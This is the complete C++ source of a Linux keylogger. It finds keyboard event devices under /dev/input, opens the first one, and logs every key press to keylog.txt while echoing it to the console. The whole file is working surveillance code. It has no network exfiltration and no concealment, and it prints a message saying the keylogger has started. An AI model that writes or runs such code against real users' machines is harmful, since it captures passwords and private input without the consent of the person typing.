#include <iostream>
#include <fstream>
#include <vector>
#include <string>
#include <dirent.h>
#include <fcntl.h>
#include <unistd.h>
#include <linux/input.h>
#include <sys/ioctl.h>
#include <cstring>

using namespace std;

// Check if device is a keyboard by querying its name
bool isKeyboard(int fd) {
    char name[256] = "Unknown";
    if (ioctl(fd, EVIOCGNAME(sizeof(name)), name) < 0) {
        return false;
    }
    string devName(name);
    // Basic check for "keyboard" substring (case-insensitive)
    for (auto & c: devName) c = tolower(c);
    return devName.find("keyboard") != string::npos;
}

int main() {
    const string devInputPath = "/dev/input/";
    vector<string> keyboardDevices;

    // Open /dev/input directory
    DIR* dir = opendir(devInputPath.c_str());
    if (!dir) {
        perror("Failed to open /dev/input");
        return 1;
    }

    // Scan for event devices
    struct dirent* entry;
    while ((entry = readdir(dir)) != nullptr) {
        string filename = entry->d_name;
        if (filename.find("event") == 0) {  // event devices start with "event"
            string fullPath = devInputPath + filename;
            int fd = open(fullPath.c_str(), O_RDONLY);
            if (fd >= 0) {
                if (isKeyboard(fd)) {
                    keyboardDevices.push_back(fullPath);
                }
                close(fd);
            }
        }
    }
    closedir(dir);

    if (keyboardDevices.empty()) {
        cout << "No keyboard devices found." << endl;
        return 1;
    }

    cout << "Keyboard devices found:" << endl;
    for (const auto& dev : keyboardDevices) {
        cout << "  " << dev << endl;
    }

    // Open the first keyboard device found for reading
    int fd = open(keyboardDevices[0].c_str(), O_RDONLY);
    if (fd < 0) {
        perror("Failed to open keyboard device");
        return 1;
    }

    ofstream logFile("keylog.txt", ios::app);
    if (!logFile.is_open()) {
        cerr << "Failed to open log file." << endl;
        close(fd);
        return 1;
    }

    struct input_event ie;
    cout << "Keylogger started. Logging keys to keylog.txt" << endl;

    // Simplified key code to string map (you can expand this)
    const char* keyNames[256] = {};
    keyNames[KEY_A] = "A"; keyNames[KEY_B] = "B"; keyNames[KEY_C] = "C";
    keyNames[KEY_D] = "D"; keyNames[KEY_E] = "E"; keyNames[KEY_F] = "F";
    keyNames[KEY_G] = "G"; keyNames[KEY_H] = "H"; keyNames[KEY_I] = "I";
    keyNames[KEY_J] = "J"; keyNames[KEY_K] = "K"; keyNames[KEY_L] = "L";
    keyNames[KEY_M] = "M"; keyNames[KEY_N] = "N"; keyNames[KEY_O] = "O";
    keyNames[KEY_P] = "P"; keyNames[KEY_Q] = "Q"; keyNames[KEY_R] = "R";
    keyNames[KEY_S] = "S"; keyNames[KEY_T] = "T"; keyNames[KEY_U] = "U";
    keyNames[KEY_V] = "V"; keyNames[KEY_W] = "W"; keyNames[KEY_X] = "X";
    keyNames[KEY_Y] = "Y"; keyNames[KEY_Z] = "Z";
    keyNames[KEY_ENTER] = "[ENTER]";
    keyNames[KEY_SPACE] = " ";
    keyNames[KEY_BACKSPACE] = "[BACKSPACE]";
    keyNames[KEY_TAB] = "[TAB]";

    while (true) {
        ssize_t bytes = read(fd, &ie, sizeof(struct input_event));
        if (bytes == (ssize_t)-1) {
            perror("Read error");
            break;
        }
        if (bytes != sizeof(struct input_event)) {
            cerr << "Unexpected read size" << endl;
            break;
        }

        if (ie.type == EV_KEY && ie.value == 1) { // key press only
            const char* keyName = (ie.code < 256) ? keyNames[ie.code] : nullptr;
            if (keyName) {
                cout << keyName;
                logFile << keyName;
            } else {
                cout << "[KEY_" << ie.code << "]";
                logFile << "[KEY_" << ie.code << "]";
            }
            cout.flush();
            logFile.flush();
        }
    }

    logFile.close();
    close(fd);

    return 0;
}
